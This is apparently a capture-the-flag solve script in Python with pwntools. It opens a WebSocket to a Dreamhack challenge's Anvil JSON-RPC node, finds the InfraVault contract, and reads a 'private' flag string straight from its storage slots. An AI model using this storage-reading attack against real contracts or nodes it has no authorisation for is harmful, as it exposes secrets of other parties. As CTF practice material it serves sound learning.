# ==================== LIBRARIES ====================

import argparse
import base64
import hashlib
import json
import os
import struct
from operator import xor

from Crypto.Hash import keccak
from pwn import context, log, remote

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"


# ==================== CHALLENGE MODULES ====================

# The neighboring infrastructure exposes an Anvil JSON-RPC WebSocket.


# ==================== HOST / PORT ====================

# Dreamhack instance shown for this challenge:
#   host3.dreamhack.games:12822 -> internal port 8545
# Run with:
#   conda run -n sage sage solve.sage host3.dreamhack.games 12822
HOST = None
PORT = None


# ==================== SUB ====================

WEBSOCKET_GUID = b"258EAFA5-E914-47DA-95CA-C5AB0DC85B11"


def websocket_handshake(io, host, port):
    """Upgrade a pwntools TCP tube to the JSON-RPC WebSocket protocol."""
    key = base64.b64encode(os.urandom(16))
    request = (
        b"GET / HTTP/1.1\r\n"
        + "Host: {}:{}\r\n".format(host, port).encode()
        + b"Upgrade: websocket\r\n"
        + b"Connection: Upgrade\r\n"
        + b"Sec-WebSocket-Version: 13\r\n"
        + b"Sec-WebSocket-Key: " + key + b"\r\n\r\n"
    )
    io.send(request)
    response = io.recvuntil(b"\r\n\r\n", timeout=5)
    if b" 101 " not in response.split(b"\r\n", 1)[0]:
        raise RuntimeError("WebSocket upgrade failed: {!r}".format(response))

    headers = {}
    for line in response.split(b"\r\n")[1:]:
        if b":" in line:
            name, value = line.split(b":", 1)
            headers[name.strip().lower()] = value.strip()
    expected = base64.b64encode(hashlib.sha1(key + WEBSOCKET_GUID).digest())
    if headers.get(b"sec-websocket-accept") != expected:
        raise RuntimeError("WebSocket accept header did not validate")


def send_ws_frame(io, payload, opcode=1):
    """Send one masked client frame, as required by RFC 6455."""
    mask = os.urandom(4)
    size = len(payload)
    if size < 126:
        header = bytes([0x80 | opcode, 0x80 | size])
    elif size < 65536:
        header = bytes([0x80 | opcode, 0x80 | 126]) + struct.pack(">H", size)
    else:
        header = bytes([0x80 | opcode, 0x80 | 127]) + struct.pack(">Q", size)
    masked = bytes(xor(int(byte), mask[int(i) & 3]) for i, byte in enumerate(payload))
    io.send(header + mask + masked)


def recv_ws_frame(io):
    """Receive and unmask one WebSocket frame from the RPC service."""
    header = io.recvn(2, timeout=8)
    if len(header) != 2:
        raise EOFError("WebSocket closed before sending a complete frame")
    opcode = header[0] & 0x0F
    masked = bool(header[1] & 0x80)
    size = header[1] & 0x7F
    if size == 126:
        size = struct.unpack(">H", io.recvn(2, timeout=8))[0]
    elif size == 127:
        size = struct.unpack(">Q", io.recvn(8, timeout=8))[0]
    mask = io.recvn(4, timeout=8) if masked else b""
    payload = io.recvn(size, timeout=8)
    if len(payload) != size:
        raise EOFError("WebSocket closed before sending the full payload")
    if masked:
        payload = bytes(xor(int(byte), mask[int(i) & 3]) for i, byte in enumerate(payload))
    return opcode, payload


def rpc_call(io, method, params, request_id):
    """Issue a single JSON-RPC request over the upgraded pwntools tube."""
    request = json.dumps({
        "jsonrpc": "2.0",
        "method": method,
        "params": params,
        "id": int(request_id),
    }).encode()
    send_ws_frame(io, request)

    while True:
        opcode, payload = recv_ws_frame(io)
        if opcode == 0x9:  # ping
            send_ws_frame(io, payload, opcode=0xA)
            continue
        if opcode == 0x8:
            raise EOFError("JSON-RPC WebSocket closed")
        if opcode != 0x1:
            continue
        response = json.loads(payload.decode())
        if response.get("id") != request_id:
            continue
        if "error" in response:
            raise RuntimeError("JSON-RPC error: {}".format(response["error"]))
        return response["result"]


def find_infravault(io):
    """Find the InfraVault deployment in block 1 and return its address."""
    block = rpc_call(io, "eth_getBlockByNumber", ["0x1", True], 1)
    if block is None:
        raise RuntimeError("chain has no block 1")
    deployments = [tx for tx in block["transactions"] if tx["to"] is None]
    for tx in deployments:
        if b"InfraVault".hex() in tx["input"].lower():
            receipt = rpc_call(io, "eth_getTransactionReceipt", [tx["hash"]], 2)
            if receipt and receipt["status"] == "0x1":
                return receipt["contractAddress"]
    raise RuntimeError("could not find a successful InfraVault deployment in block 1")


def read_long_string(io, address, slot):
    """Read a Solidity string from a storage slot, including long-string data."""
    encoded_length = int(rpc_call(
        io, "eth_getStorageAt", [address, "0x{:x}".format(slot), "latest"], 3
    ), 16)
    if encoded_length & 1:
        length = (encoded_length - 1) // 2
        digest = keccak.new(digest_bits=256)
        digest.update(slot.to_bytes(32, "big"))
        data_slot = int.from_bytes(digest.digest(), "big")
        data = b""
        for i in range((length + 31) // 32):
            word = rpc_call(
                io,
                "eth_getStorageAt",
                [address, "0x{:064x}".format(data_slot + i), "latest"],
                4 + i,
            )
            data += bytes.fromhex(word[2:])
        return data[:length]

    length = encoded_length // 2
    return encoded_length.to_bytes(32, "big")[-length:] if length else b""


# ==================== ATTACK ====================

def attack(io, host, port):
    """Read the flag string from the adjacent InfraVault contract storage."""
    websocket_handshake(io, host, port)
    address = find_infravault(io)
    log.success("InfraVault deployed at %s", address)
    flag = read_long_string(io, address, 0).decode("ascii")
    if not (flag.startswith("DH{") and flag.endswith("}")):
        raise ValueError("slot 0 did not contain a Dreamhack flag: {!r}".format(flag))
    return flag


# ==================== CORE ====================

def main():
    parser = argparse.ArgumentParser(description="Read the neighboring InfraVault over JSON-RPC")
    parser.add_argument("host", nargs="?", default=HOST,
                        help="authorized challenge instance hostname")
    parser.add_argument("port", nargs="?", type=int, default=PORT,
                        help="authorized challenge instance WebSocket port")
    args = parser.parse_args()
    if not args.host or not args.port:
        parser.error("provide HOST and PORT as positional arguments")

    io = remote(args.host, args.port)
    try:
        flag = attack(io, args.host, args.port)
        log.success("Flag: %s", flag)
    finally:
        io.close()


if __name__ == "__main__":
    main()
